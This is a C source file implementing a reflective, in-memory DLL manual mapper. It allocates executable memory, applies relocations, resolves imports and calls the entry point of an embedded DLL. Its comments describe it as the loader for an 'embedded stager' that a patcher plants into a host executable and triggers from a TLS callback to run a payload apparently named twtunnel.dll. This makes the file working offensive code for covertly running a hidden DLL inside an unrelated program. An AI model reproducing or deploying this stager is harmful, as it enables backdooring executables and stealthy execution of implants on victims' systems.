// embedded_loader.c — minimal in-memory PE manual mapper.
//
// LoadEmbeddedDll() takes a pointer to a DLL's full disk-image bytes plus a
// pre-resolved table of Win32 APIs, and:
//   1. VirtualAllocs SizeOfImage bytes RWX
//   2. Copies headers + each section into the new image at its target VA
//   3. Applies base relocations from .reloc
//   4. Resolves the IAT by walking the import directory (LoadLibraryA + GetProcAddress)
//   5. Calls DllMain(new_base, DLL_PROCESS_ATTACH, NULL)
//
// Design choices (per advisor 2026-05-30):
//   - APIs are passed in by caller. We do NOT walk PEB or scan kernel32.
//     For test_rdi.exe this is filled trivially (GetProcAddress on kernel32);
//     for the embedded stager the patcher fills the table from host EXE's
//     existing IAT slots. Keeps loader 100% position-independent without the
//     usual Stephen Fewer hand-rolled hash tables.
//   - DLL base + size passed explicitly — no scanning back for "MZ"
//     (would false-positive on data bytes inside the embedded DLL).
//   - Caller (e.g. TLS callback) is responsible for spawning a thread first
//     so we run outside DLL_PROCESS_ATTACH loader lock. We don't enforce that
//     here; we just do the work.

#define WIN32_LEAN_AND_MEAN
#include <windows.h>

#include "embedded_loader.h"

// Cast helpers
#define RVA(base, off)  ((BYTE*)(base) + (off))

// DllMain prototype
typedef BOOL (WINAPI *dllmain_t)(HMODULE, DWORD, LPVOID);

void __cdecl LoadEmbeddedDll(const void* dll_disk, SIZE_T dll_size,
                             const loader_apis_t* api)
{
    (void)dll_size;  // we trust SizeOfImage from the header

    const BYTE* src = (const BYTE*)dll_disk;
    const IMAGE_DOS_HEADER* dos = (const IMAGE_DOS_HEADER*)src;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return;
    const IMAGE_NT_HEADERS64* nt = (const IMAGE_NT_HEADERS64*)(src + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return;
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) return;

    SIZE_T image_size = nt->OptionalHeader.SizeOfImage;
    ULONGLONG preferred_base = nt->OptionalHeader.ImageBase;

    // 1. Allocate target image. Try preferred base first; if it's taken,
    //    let the OS pick — relocation handles the shift.
    BYTE* dst = (BYTE*)api->VirtualAlloc((LPVOID)preferred_base, image_size,
                                          MEM_RESERVE | MEM_COMMIT,
                                          PAGE_EXECUTE_READWRITE);
    if (!dst) {
        dst = (BYTE*)api->VirtualAlloc(NULL, image_size,
                                        MEM_RESERVE | MEM_COMMIT,
                                        PAGE_EXECUTE_READWRITE);
    }
    if (!dst) return;

    // 2. Copy headers
    SIZE_T hdr_size = nt->OptionalHeader.SizeOfHeaders;
    for (SIZE_T i = 0; i < hdr_size; i++) dst[i] = src[i];

    // 3. Copy sections to their VirtualAddress (in-memory layout)
    const IMAGE_SECTION_HEADER* sect = (const IMAGE_SECTION_HEADER*)
        ((const BYTE*)&nt->OptionalHeader + nt->FileHeader.SizeOfOptionalHeader);
    WORD n_sect = nt->FileHeader.NumberOfSections;
    for (WORD i = 0; i < n_sect; i++) {
        const IMAGE_SECTION_HEADER* s = &sect[i];
        if (s->SizeOfRawData == 0) continue;
        const BYTE* from = src + s->PointerToRawData;
        BYTE* to = dst + s->VirtualAddress;
        SIZE_T copy = s->SizeOfRawData;
        for (SIZE_T j = 0; j < copy; j++) to[j] = from[j];
    }

    // 4. Apply base relocations
    LONGLONG delta = (LONGLONG)((ULONGLONG)dst - preferred_base);
    if (delta != 0) {
        const IMAGE_DATA_DIRECTORY* relocDir =
            &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
        if (relocDir->Size > 0) {
            const IMAGE_BASE_RELOCATION* rel =
                (const IMAGE_BASE_RELOCATION*)(dst + relocDir->VirtualAddress);
            const BYTE* relocEnd = (const BYTE*)rel + relocDir->Size;
            while ((const BYTE*)rel < relocEnd && rel->SizeOfBlock > 0) {
                DWORD count = (rel->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
                const WORD* entries = (const WORD*)((const BYTE*)rel + sizeof(IMAGE_BASE_RELOCATION));
                BYTE* page = dst + rel->VirtualAddress;
                for (DWORD k = 0; k < count; k++) {
                    WORD e = entries[k];
                    DWORD type = e >> 12;
                    DWORD offset = e & 0xFFF;
                    if (type == IMAGE_REL_BASED_DIR64) {
                        ULONGLONG* p = (ULONGLONG*)(page + offset);
                        *p = (ULONGLONG)((LONGLONG)*p + delta);
                    } else if (type == IMAGE_REL_BASED_HIGHLOW) {
                        DWORD* p = (DWORD*)(page + offset);
                        *p = (DWORD)((LONGLONG)*p + delta);
                    }
                    // IMAGE_REL_BASED_ABSOLUTE (0) = padding, skip
                }
                rel = (const IMAGE_BASE_RELOCATION*)((const BYTE*)rel + rel->SizeOfBlock);
            }
        }
    }

    // 5. Resolve imports
    const IMAGE_DATA_DIRECTORY* impDir =
        &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (impDir->Size > 0) {
        IMAGE_IMPORT_DESCRIPTOR* iid = (IMAGE_IMPORT_DESCRIPTOR*)(dst + impDir->VirtualAddress);
        for (; iid->Name; iid++) {
            const char* dllname = (const char*)(dst + iid->Name);
            HMODULE mod = api->LoadLibraryA(dllname);
            if (!mod) continue;
            ULONGLONG* ilt = (ULONGLONG*)(dst + (iid->OriginalFirstThunk ? iid->OriginalFirstThunk : iid->FirstThunk));
            ULONGLONG* iat = (ULONGLONG*)(dst + iid->FirstThunk);
            for (; *ilt; ilt++, iat++) {
                FARPROC addr = NULL;
                if (*ilt & IMAGE_ORDINAL_FLAG64) {
                    addr = api->GetProcAddress(mod, (LPCSTR)(*ilt & 0xFFFF));
                } else {
                    IMAGE_IMPORT_BY_NAME* imp = (IMAGE_IMPORT_BY_NAME*)(dst + (*ilt & 0x7FFFFFFF));
                    addr = api->GetProcAddress(mod, imp->Name);
                }
                *iat = (ULONGLONG)addr;
            }
        }
    }

    // (TLS callbacks of the mapped DLL — twtunnel.dll has none, skip.)

    // 6. Make code section executable + flush instruction cache (we allocated RWX
    //    so this is a no-op for permissions, but the flush is still good practice).
    if (api->FlushInstructionCache) {
        api->FlushInstructionCache((HANDLE)(LONG_PTR)-1, dst, image_size);
    }

    // 7. Call entry point (DllMain) with DLL_PROCESS_ATTACH
    if (nt->OptionalHeader.AddressOfEntryPoint) {
        dllmain_t entry = (dllmain_t)(dst + nt->OptionalHeader.AddressOfEntryPoint);
        entry((HMODULE)dst, DLL_PROCESS_ATTACH, NULL);
    }
}
